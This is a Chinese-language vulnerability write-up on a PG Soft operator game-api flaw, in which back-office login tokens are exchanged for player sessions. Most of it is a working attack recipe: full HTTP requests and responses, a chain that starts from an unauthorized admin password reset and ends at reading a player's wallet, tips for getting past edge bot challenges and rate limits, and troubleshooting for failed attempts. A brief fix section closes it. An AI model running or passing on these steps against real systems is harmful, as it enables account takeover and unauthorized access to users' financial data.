# PG Soft 运营商 game-api：后台登录会话被当作玩家会话（otk=静态 ot + os=ops）

> 与 kb#1151（同一接口的 `otk` 非一次性/可重放）**不同**：那条是「玩家 otk 长效」，本条是「**后台 ot/ops 被当成玩家凭证**」——身份命名空间混淆导致的权限提升，前置条件与影响面完全不同，故独立成条。

## 结论
- `/web-api/auth/session/v2/verifyOperatorPlayerSession` 同时服务「玩家 otk 换票」和本不该通过的「运营商后台会话换票」。
- 传 `otk=<运营商后台静态 ot>` + `os=<后台当前 ops>` 即返回完整玩家会话：
  `dt{pid,pcd,tk(atk),eatk,sdn,cc,gm[]}`
- 铸出的 `atk` / `eatk` 可直接驱动业务代理：读游戏目录、读该玩家钱包。
- 身份映射来自运营商回调侧：已映射为玩家的后台账号成功，未映射的账号被运营商以 `601` 拒绝。

## 前置条件
1. 一个运营商后台账号口令（本链路由同产品 `/web-api/login/resetPassword` 未授权重置获得）。
2. 该后台账号在运营商侧**已被映射为游戏玩家**（实测 `admin`、`test` 是；`user1` 不是）。
3. 表单 `Content-Type: application/x-www-form-urlencoded`，带 `Origin`/`Referer: https://m.<domain>`。
4. 目标有边缘防护（如 alicfw）时先离线解算挑战 cookie，限速 ≤3 req/s。
5. 本机有系统代理时必须 `curl --noproxy '*'` / `requests.Session().trust_env=False`，否则代理页会造出假 200。

## 复现步骤

### 1) 取运营商后台会话（ot / ops）
```http
POST /web-api/login/login HTTP/1.1
Host: <API_HOST>
Content-Type: application/x-www-form-urlencoded

u=<ADMIN>&p=<PASS>&si=1
```
```http
HTTP/1.1 200
{"d":{"ot":"<OT>","ops":"<OPS>","rup":false},"c":"00"}
```

### 2) 用后台会话换玩家会话（核心）
```http
POST /web-api/auth/session/v2/verifyOperatorPlayerSession HTTP/1.1
Host: <API_HOST>
Content-Type: application/x-www-form-urlencoded
Origin: https://m.<domain>
Referer: https://m.<domain>/

otk=<OT>&os=<OPS>&btt=1&vc=2&pf=1&l=zh&gi=<gid>
```
```http
HTTP/1.1 200, len≈1940
{"dt":{"pid":"<PID>","pcd":"<admin>","tk":"<ATK>","eatk":"<EATK>",
       "sdn":"api","cc":"CNY","gm":[{"gid":<gid>,"rtp":{...},"mxe":<n>,"mxehr":<n>}]}}
```
- `dt.tk` = atk（业务令牌）
- `dt.eatk` = 加密侧令牌，**使用时须 URL 编码**
- `dt.pcd` = 该后台账号映射到的玩家 pgid（实测 `admin`、`test`）

### 3) 对照组（证明是身份映射缺陷，不是通配）
| 输入 | 结果 |
|---|---|
| 已映射后台账号 `admin` / `test` | 200，返回 pid/pcd/atk/eatk |
| 未映射后台账号 `user1` | `{"cd":"1310","msg":"...error code : 601"}`（运营商回调拒绝） |
| 随机 UUID 作 `os` | `1310` / `506` |

有 601/506 对照，才能排除「任何 otk/os 都放行」的通配式误报。

### 4) 铸出的 atk 在业务面真实生效
```http
POST /web-api/game-proxy/v2/GameName/Get HTTP/1.1
Host: <API_HOST>
Content-Type: application/x-www-form-urlencoded

lang=zh&atk=<ATK>&btt=1&pf=1&gid=<gid>
```
```http
HTTP/1.1 200, len≈4250
{"dt":{"0":"大厅","1":"<游戏名>","2":"<游戏名>", ...}}
```

```http
POST /web-api/game-proxy/v2/GameWallet/Get HTTP/1.1
Host: <API_HOST>
Content-Type: application/x-www-form-urlencoded

isagw=true&btt=1&wk=0_C&atk=<ATK>&eatk=<urlencode(EATK)>&pf=1&gid=<gid>
```
```http
HTTP/1.1 200, len≈218
{"dt":{"cc":"CNY","tb":0.00,"pb":0.00,"cb":0.00,"ch":{"k":"0_C"}},"err":null}
```
`GameWallet/Get` 返回的是**该玩家身份对应的真实钱包对象**，不是静态页面数据。

## 判据
1. `verifyOperatorPlayerSession` 用后台 `ot/ops` 返回 200 且 `dt.tk` 非空、`dt.pcd` = 后台账号名；
2. 未映射账号/随机 os 返回 `1310`+`601`/`506`（有对照）；
3. 铸出的 atk 调 `game-proxy` 业务接口 200 且返回真实业务数据（游戏目录、钱包）。
三条同时成立 → 后台账号权限被提升为游戏业务面会话权限。

## 影响与串联
- 未认证攻击者链：**resetPassword 未授权重置后台口令 → login 取 ot/ops → verifyOperatorPlayerSession 换 atk/eatk → 读该玩家游戏目录与钱包**。
- 危害边界：越权范围等于「该后台账号在运营商侧映射到的那一个玩家」；跨玩家身份改写（改 os 冒充他人）本次未做，留作后续验证项。
- 若后台账号同时具备运营管理权限，则该会话还可作为游戏侧身份继续横向（取决于该玩家 gm 字段与业务接口授权）。

## 失败常见原因
- **601**：账号在运营商侧没有玩家映射 → 换已映射账号（admin/test）先做对照；
- **506 / 1310**：`os` 不是有效 ops → 回填后台登录返回的 ops 原值，不要自造 UUID；
- **非 200 / 空 dt**：漏 `Origin`/`Referer`、Content-Type 不是表单、或被边缘挑战（alicfw）拦截；
- **业务面 1302 "Invalid player session"**：把 otk 当 atk 用，或 eatk 未 URL 编码；
- **假 200**：本机代理导致，务必 `--noproxy '*'` 并核对响应长度与 JSON 结构。

## 修复建议
- 换票接口必须校验调用方身份域：后台 `ot/ops` 不得作为玩家会话凭证；
- 运营商与玩家两套令牌使用不同密钥与校验逻辑，禁止跨域互认；
- 后台会话 → 玩家会话若确需联动，应显式授权、可审计、最小权限，并对映射关系做客户端/来源校验。